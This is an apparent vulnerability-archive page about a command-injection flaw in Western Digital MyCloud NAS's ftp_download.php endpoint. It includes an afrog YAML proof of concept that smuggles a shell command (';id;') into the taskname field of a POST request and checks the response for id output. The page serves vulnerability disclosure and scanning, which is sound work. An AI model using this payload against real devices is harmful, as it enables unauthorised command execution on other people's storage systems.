---
title: 'wd-nas-ftp-download-rce: 西部数码NAS-ftp_download.php接口存在命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 西部数码NAS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wd-nas-ftp-download-rce.yaml
biupoc_url: https://poc.biu.life/ti/vB2H3fJ74hhD3ibOSSWe6-syep5rNXTUQ3SgKnWZn67yo4P1GpLhQKxUzZ_-gJW21zeYiAYDh_JTExVmm5NN28SmSiM4AFsnZh2ElISThfBkWFMwG3zYhBByLh00zXktNTe1Ny3i_e1y5vQ
references:
- https://mrxn.net/jswz/west-nas-ftp_download-rce.html
- https://cn-sec.com/archives/4388870.html
- https://www.anquanke.com/post/id/85673
- https://www.anquanke.com/post/id/85705
- https://wiki.exploitee.rs/index.php/Western_Digital_MyCloud
- https://mrxn.net/tag/rce/page/4
- https://www.anquanke.com/post/id/161579
- https://nosec.org/m/share/2664.html
- https://bnbdr.github.io/posts/wd/
---

# wd-nas-ftp-download-rce: 西部数码NAS-ftp_download.php接口存在命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vB2H3fJ74hhD3ibOSSWe6-syep5rNXTUQ3SgKnWZn67yo4P1GpLhQKxUzZ_-gJW21zeYiAYDh_JTExVmm5NN28SmSiM4AFsnZh2ElISThfBkWFMwG3zYhBByLh00zXktNTe1Ny3i_e1y5vQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：西部数码NAS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Western Digital MyCloud NAS是一款网络附加存储设备,旨在提供集中存储和共享解决方案。它允许用户在家中或办公室通过网络访问文件,支持多种设备的备份和共享。西部数码NAS ftp_download.php接口存在命令执行漏洞

## PoC

```yaml
id: wd-nas-ftp-download-rce

info:
  name: 西部数码NAS-ftp_download.php接口存在命令执行漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    Western Digital MyCloud NAS是一款网络附加存储设备,旨在提供集中存储和共享解决方案。它允许用户在家中或办公室通过网络访问文件,支持多种设备的备份和共享。西部数码NAS ftp_download.php接口存在命令执行漏洞
  reference:
    - https://mp.weixin.qq.com/s/P4g63IEhe-047Y7EjerKPg
  tags: WD,nas,rce
  created: 2025/08/21

rules:
  r0:
    request:
      method: POST
      path: /web/addons/ftp_download.php
      body: |
        action=create&taskname=";id;"&host=127.0.0.1&user=test&pwd=test&dest_dir=/tmp&schedule=0&lang=en
    expression: >-
      response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.raw)

expression: r0()
```

独立文件：[`pocs/2025/2025_wd-nas-ftp-download-rce-西部数码nas-ftp-download-php接口存在命令执行漏洞.yaml`](../../pocs/2025/2025_wd-nas-ftp-download-rce-西部数码nas-ftp-download-php接口存在命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wd-nas-ftp-download-rce.yaml
- https://mrxn.net/jswz/west-nas-ftp_download-rce.html
- https://cn-sec.com/archives/4388870.html
- https://www.anquanke.com/post/id/85673
- https://www.anquanke.com/post/id/85705
- https://wiki.exploitee.rs/index.php/Western_Digital_MyCloud
- https://mrxn.net/tag/rce/page/4
- https://www.anquanke.com/post/id/161579
- https://nosec.org/m/share/2664.html
- https://bnbdr.github.io/posts/wd/
